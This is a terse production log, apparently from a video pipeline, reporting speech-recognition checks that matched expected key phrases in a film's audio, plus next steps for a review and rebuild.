Whole-film ASR (small.en, `film_v7_asr.txt`): 13 of 18 keys FOUND in one pass; the 5 misses were the long-file skip over guest clips at segment
starts plus two form misses ("5 testers" digit; "nature / cannot be fooled" split across lines). Re-run per card slot on the film's own audio
(`§FILM_SLOT_ASR`): card 0 "human error", 3 "raising the floor", 5 "throttle up", 11 "not great", 16 "covers them up", 18 "fell off" — all FOUND.
**Next: red1 watches v7 → notes → v8** (rebuild = `voice.py` + `train.py` only; delete changed cards from `$W` when train.py changes).
